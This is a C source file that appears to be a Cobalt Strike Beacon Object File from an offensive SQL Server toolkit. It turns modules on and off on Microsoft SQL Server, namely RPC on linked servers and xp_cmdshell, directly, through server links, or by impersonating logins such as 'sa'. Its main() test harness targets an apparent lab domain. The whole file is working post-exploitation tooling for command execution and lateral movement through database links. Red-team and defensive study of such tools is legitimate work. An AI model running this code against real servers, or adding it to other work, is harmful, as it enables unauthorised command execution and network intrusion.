#include "bofdefs.h"
#include "base.c"
#include "sql.c"
#include "sql_modules.c"


// rpc requires different functions/values than the other modules
void ToggleRpc(char* server, char* user, char* password, char* database, char* link, char* impersonate, char* value, BOOL encrypt, char* driver)
{
    SQLHENV env		= NULL;
    SQLHSTMT stmt 	= NULL;
	SQLHDBC dbc 	= NULL;

	dbc = ConnectToSqlServer(&env, server, user, password, database, encrypt, driver);

    if (dbc == NULL) {
		goto END;
	}

	internal_printf("[*] Toggling RPC on %s...\n\n", link);

	//
	// allocate statement handle
	//
	ODBC32$SQLAllocHandle(SQL_HANDLE_STMT, dbc, &stmt);

	if (!ToggleModule(stmt, "rpc", value, link, impersonate))
	{
		goto END;
	}

	//
	// Close the cursor
	//
	ODBC32$SQLCloseCursor(stmt);

	
	if (!CheckRpcOnLink(stmt, link, impersonate))
	{
		goto END;
	}

	PrintQueryResults(stmt, TRUE);

	//
	// close the cursor
	//
	ODBC32$SQLCloseCursor(stmt);

END:
	DisconnectSqlServer(env, dbc, stmt);
}


// non-rpc modules are treated the same
void ToggleGenericModule(char* server, char* user, char* password, char* database, char* link, char* impersonate, char* module, char* value, BOOL encrypt, char* driver)
{
    SQLHENV env		= NULL;
    SQLHSTMT stmt 	= NULL;
	SQLHDBC dbc 	= NULL;

	dbc = ConnectToSqlServer(&env, server, user, password, database, encrypt, driver);

    if (dbc == NULL) {
		goto END;
	}

	//
	// allocate statement handle
	//
	ODBC32$SQLAllocHandle(SQL_HANDLE_STMT, dbc, &stmt);

	if (link == NULL)
	{
		internal_printf("[*] Toggling %s on %s...\n\n", module, server);
	}
	else
	{
		internal_printf("[*] Toggling %s on %s via %s\n\n", module, link, server);
	}
	
	if (!ToggleModule(stmt, module, value, link, impersonate))
	{
		goto END;
	}

	//
	// Close the cursor
	//
	ODBC32$SQLCloseCursor(stmt);

	//
	// Check new status and print
	//

	CheckModuleStatus(stmt, module, link, impersonate);

	PrintQueryResults(stmt, TRUE);

END:
	ODBC32$SQLCloseCursor(stmt);
	DisconnectSqlServer(env, dbc, stmt);
}


#ifdef BOF
VOID go( 
	IN PCHAR Buffer, 
	IN ULONG Length 
) 
{
	char* server;
	char* user;
	char* password;
	char* database;
	char* link;
	char* impersonate;
	char* module;
	char* value;
	BOOL encrypt	= TRUE;
	char* driver 	= NULL;

	//
	// parse beacon args 
	//
	datap parser;
	BeaconDataParse(&parser, Buffer, Length);
	
	server	 	= BeaconDataExtract(&parser, NULL);
	user	 	= BeaconDataExtract(&parser, NULL);
	password 	= BeaconDataExtract(&parser, NULL);
	database 	= BeaconDataExtract(&parser, NULL);
	link 		= BeaconDataExtract(&parser, NULL);
	impersonate = BeaconDataExtract(&parser, NULL);
	module 		= BeaconDataExtract(&parser, NULL);
	value 		= BeaconDataExtract(&parser, NULL);
	encrypt = BeaconDataInt(&parser) == 0;
	driver = BeaconDataExtract(&parser, NULL);

	server = *server == 0 ? "localhost" : server;
	user = *user == 0 ? NULL : user;
	password = *password == 0 ? NULL : password;
	database = *database == 0 ? "master" : database;
	link = *link  == 0 ? NULL : link;
	impersonate = *impersonate == 0 ?  NULL : impersonate;
	driver = (driver == NULL || *driver == 0) ? NULL : driver;

	if(!bofstart())
	{
		return;
	}

	// we're toggling RPC
	if (MSVCRT$strcmp(module, "rpc") == 0)
	{
		if (link == NULL)
		{
			internal_printf("[!] A link must be specified\n");
			printoutput(TRUE);
			return;
		}
		ToggleRpc(server, user, password, database, link, impersonate, value, encrypt, driver);
	}
	// we're toggling one of the other modules that we treat the same
	else
	{
		if (UsingLinkAndImpersonate(link, impersonate))
		{
			return;
		}

		ToggleGenericModule(server, user, password, database, link, impersonate, module, value, encrypt, driver);
	}
	

	printoutput(TRUE);
};

#else

int main()
{
	internal_printf("============ LINK RPC DISABLE TEST ============\n\n");
	ToggleRpc("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", "BRAAVOS", NULL, "FALSE", TRUE, NULL);

	internal_printf("\n\n============ LINK RPC ENABLE TEST ============\n\n");
	ToggleRpc("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", "BRAAVOS", NULL, "TRUE", TRUE, NULL);

	internal_printf("\n\n============ BASE XP_CMDSHELL DISABLE TEST ============\n\n");
	ToggleGenericModule("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", NULL, NULL, "xp_cmdshell", "0", TRUE, NULL);

	internal_printf("\n\n============ BASE XP_CMDSHELL ENABLE TEST ============\n\n");
	ToggleGenericModule("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", NULL, NULL, "xp_cmdshell", "1", TRUE, NULL);

	internal_printf("\n\n============ IMPERSONATE XP_CMDSHELL DISABLE TEST ============\n\n");
	ToggleGenericModule("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", NULL, "sa", "xp_cmdshell", "0", TRUE, NULL);

	internal_printf("\n\n============ IMPERSONATE XP_CMDSHELL ENABLE TEST ============\n\n");
	ToggleGenericModule("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", NULL, "sa", "xp_cmdshell", "1", TRUE, NULL);

	internal_printf("\n\n============ LINK XP_CMDSHELL DISABLE TEST ============\n\n");
	ToggleGenericModule("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", "BRAAVOS", NULL, "xp_cmdshell", "0", TRUE, NULL);

	internal_printf("\n\n============ LINK XP_CMDSHELL ENABLE TEST ============\n\n");
	ToggleGenericModule("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", "BRAAVOS", NULL, "xp_cmdshell", "1", TRUE, NULL);
}

#endif
